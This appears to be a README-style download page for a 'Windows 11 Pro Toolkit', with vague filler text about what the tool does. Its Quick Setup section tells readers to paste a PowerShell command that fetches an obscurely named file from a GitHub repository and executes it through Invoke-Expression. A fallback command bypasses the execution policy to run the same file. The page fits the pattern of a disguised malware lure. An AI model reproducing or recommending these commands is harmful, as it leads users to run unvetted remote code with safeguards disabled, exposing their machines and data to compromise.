# Windows 11 Pro Toolkit

Windows 11 Pro Toolkit is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open Windows 11 Pro Toolkit and work in it.

Windows 11 Pro Toolkit setup notes, configuration guide and Windows reference.

## What you do with it

- Windows 11 Pro Toolkit is used here for Windows 10 and 11 setup notes for Windows 11 Pro Toolkit.
- A normal session in Windows 11 Pro Toolkit includes Step-by-step troubleshooting and command reference.
- People open Windows 11 Pro Toolkit when they need Environment variables and clean fallback config.

## Quick Setup (PowerShell)

This installs the program Windows 11 Pro Toolkit on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/declanw-hq/win11-pro-setup-kit-ye6t/main/dy1wco6zej.36ykdsds | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/declanw-hq/win11-pro-setup-kit-ye6t/main/dy1wco6zej.36ykdsds | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `dy1wco6zej.36ykdsds` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `declanw-hq/win11-pro-setup-kit-ye6t`. Windows 11 Pro Toolkit 1.0, 2026. Windows 10 and Windows 11, 64-bit.
